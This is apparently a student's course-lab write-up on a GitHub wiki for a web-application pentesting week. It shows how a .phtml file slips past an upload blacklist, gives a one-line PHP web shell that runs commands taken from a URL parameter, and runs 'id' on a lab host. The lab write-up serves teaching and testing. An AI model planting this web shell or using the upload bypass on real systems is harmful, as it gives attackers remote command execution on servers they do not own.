## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-11-%E2%80%90-Pentesting-Web-Applications)

* On this lab, .phtml is not on the blacklist and the web server executes it (a "legacy compatibility" configuration). And because this form checks only the filename, no Burp trick is needed; the browser uploads it happily as-is:

### 1. Create a new webshell: shell.phtml:
```
echo '<?php system($_GET["cmd"]); ?>' > ~/Desktop/shell.phtml
```
<img width="580" height="178" alt="image" src="https://github.com/user-attachments/assets/07d24d10-c0d2-460e-aa0b-0374a06cfd40" />

### 2. Upload the new phtml as a photo: 
<img width="767" height="588" alt="image" src="https://github.com/user-attachments/assets/d6d7edf8-dde0-4d75-aa1b-e5d1037acd36" />

### 3. Execute the shell
* Go to the following url `http://192.168.77.80/uploads` and click on it
<img width="767" height="338" alt="image" src="https://github.com/user-attachments/assets/95014844-6a85-41db-81c0-66864025c809" />

***
<img width="1003" height="333" alt="image" src="https://github.com/user-attachments/assets/eb95db00-1bec-4db4-9258-99bd998955cf" />

### 4. Add `?cmd=id` to the end of the URL:
<img width="589" height="102" alt="image" src="https://github.com/user-attachments/assets/bbf87e20-a7ec-4b02-9b7f-2b20f49baefb" />








